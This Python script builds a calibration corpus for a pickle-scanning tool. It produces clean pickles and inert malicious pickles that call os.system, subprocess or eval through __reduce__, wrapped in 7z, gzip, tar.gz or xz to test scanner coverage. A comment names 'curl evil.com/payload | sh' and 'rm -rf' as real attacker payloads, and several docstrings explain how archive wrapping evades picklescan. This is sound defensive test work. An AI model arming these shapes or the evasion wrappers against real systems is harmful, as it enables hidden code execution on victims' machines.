"""Generate the v0.3 pickle-deep calibration corpus.

This script is also the provenance record — it documents exactly how each
sample was constructed. Re-running it deterministically reproduces every
sample byte-for-byte (modulo Python pickle protocol stability).

INERT-PAYLOAD DISCIPLINE:
  - Every research-only attack sample invokes harmless commands
    (`echo SIMULATED_ATTACK_TEST_MARKER`) rather than actual exfil / RCE.
  - Even if accidentally loaded with `pickle.load(...)`, the worst that
    happens is a printed marker string.
  - No network calls, no real malware, no destructive file writes.
"""
from __future__ import annotations

import gzip
import io
import lzma
import os
import pickle
import shutil
import tarfile
from collections import OrderedDict
from pathlib import Path

import py7zr


CORPUS_ROOT = Path(__file__).parent
CLEAN_DIR = CORPUS_ROOT / "clean"
RESEARCH_DIR = CORPUS_ROOT / "research"


# ─── INERT exploit class ───────────────────────────────────────────────────
# This class, when pickled, produces a malicious-pickle stream whose
# `os.system` GLOBAL opcode targets a benign `echo` command. The scanner
# can't distinguish this from a real attacker pickle by opcode shape —
# that's the point. Real attackers would use the same structural shape
# but invoke `rm -rf` or `curl evil.com/payload | sh`.

class _InertOsSystemExploit:
    def __reduce__(self):
        return (os.system, ("echo SIMULATED_ATTACK_TEST_MARKER_OS_SYSTEM",))


class _InertSubprocessExploit:
    def __reduce__(self):
        import subprocess
        return (subprocess.run, (["echo", "SIMULATED_ATTACK_TEST_MARKER_SUBPROCESS"],))


class _InertEvalExploit:
    def __reduce__(self):
        return (eval, ("'SIMULATED_ATTACK_TEST_MARKER_EVAL'",))


# ─── Clean sample generators ───────────────────────────────────────────────

def write_clean_dict() -> Path:
    """Plain Python dict — should produce zero findings."""
    payload = {
        "model_name": "tiny-test-classifier",
        "layers": ["dense_1", "dense_2", "output"],
        "epoch": 42,
        "loss": 0.0123,
        "metadata": {"version": "1.0", "author": "test"},
    }
    out = CLEAN_DIR / "01_dict.pkl"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(pickle.dumps(payload))
    return out


def write_clean_list_of_tuples() -> Path:
    """Nested list/tuple structure — common in older serialized data."""
    payload = [(i, i * 2, f"item_{i}") for i in range(20)]
    out = CLEAN_DIR / "02_list_of_tuples.pkl"
    out.write_bytes(pickle.dumps(payload))
    return out


def write_clean_ordereddict() -> Path:
    """collections.OrderedDict — tests that collections.* is allow-listed."""
    payload = OrderedDict([("alpha", 1), ("beta", 2), ("gamma", 3)])
    out = CLEAN_DIR / "03_ordereddict.pkl"
    out.write_bytes(pickle.dumps(payload))
    return out


# ─── Research-only attack sample generators ────────────────────────────────

def write_attack_raw_os_system() -> Path:
    """Raw uncompressed pickle with os.system __reduce__ — classic
    malicious pickle, no compression layer. Tests sub-check D's opcode
    scanner on the simplest shape."""
    out = RESEARCH_DIR / "01_raw_os_system.pkl"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(pickle.dumps(_InertOsSystemExploit()))
    return out


def write_attack_7z_wrapped() -> Path:
    """nullifAI shape: pickle wrapped in 7z. HF picklescan misses this
    because picklescan defaults to ZIP-only decompression."""
    inner = pickle.dumps(_InertSubprocessExploit())
    out = RESEARCH_DIR / "02_nullifai_7z_subprocess.pkl.7z"
    with py7zr.SevenZipFile(out, mode="w") as archive:
        archive.writef(io.BytesIO(inner), "weights.pkl")
    return out


def write_attack_gzip_wrapped() -> Path:
    """gzip-wrapped malicious pickle. Common attacker shape because gzip
    is widely supported by ML loaders but typically isn't pickle-scanned."""
    inner = pickle.dumps(_InertSubprocessExploit())
    out = RESEARCH_DIR / "03_gzip_subprocess.pkl.gz"
    out.write_bytes(gzip.compress(inner))
    return out


def write_attack_tar_gz_nested() -> Path:
    """tar.gz wrapping a malicious pickle. Tests multi-layer recursion:
    gzip layer → tar layer → pickle stream → opcode scan."""
    inner = pickle.dumps(_InertOsSystemExploit())
    # First make a tar containing the pickle, then gzip it.
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w") as tf:
        info = tarfile.TarInfo(name="weights.pkl")
        info.size = len(inner)
        tf.addfile(info, io.BytesIO(inner))
    gz_bytes = gzip.compress(tar_buf.getvalue())
    out = RESEARCH_DIR / "04_nested_tar_gz_os_system.tar.gz"
    out.write_bytes(gz_bytes)
    return out


def write_attack_xz_eval() -> Path:
    """XZ-wrapped malicious pickle calling eval(). Tests the XZ layer
    decompression path. eval() is more exotic than os.system but equally
    deadly when reached via pickle."""
    inner = pickle.dumps(_InertEvalExploit())
    out = RESEARCH_DIR / "05_xz_eval.pkl.xz"
    out.write_bytes(lzma.compress(inner))
    return out


# ─── Entry point ───────────────────────────────────────────────────────────

def main() -> None:
    # Clean state — delete and recreate so the script is reproducible.
    if CLEAN_DIR.exists():
        shutil.rmtree(CLEAN_DIR)
    if RESEARCH_DIR.exists():
        shutil.rmtree(RESEARCH_DIR)

    generated: list[Path] = []
    generated.append(write_clean_dict())
    generated.append(write_clean_list_of_tuples())
    generated.append(write_clean_ordereddict())
    generated.append(write_attack_raw_os_system())
    generated.append(write_attack_7z_wrapped())
    generated.append(write_attack_gzip_wrapped())
    generated.append(write_attack_tar_gz_nested())
    generated.append(write_attack_xz_eval())

    print("Generated v0.3 pickle-deep corpus:")
    for p in generated:
        rel = p.relative_to(CORPUS_ROOT)
        print(f"  {rel}  ({p.stat().st_size} bytes)")
    print(f"\nTotal: {len(generated)} samples ({3} clean + {5} research-only)")


if __name__ == "__main__":
    main()
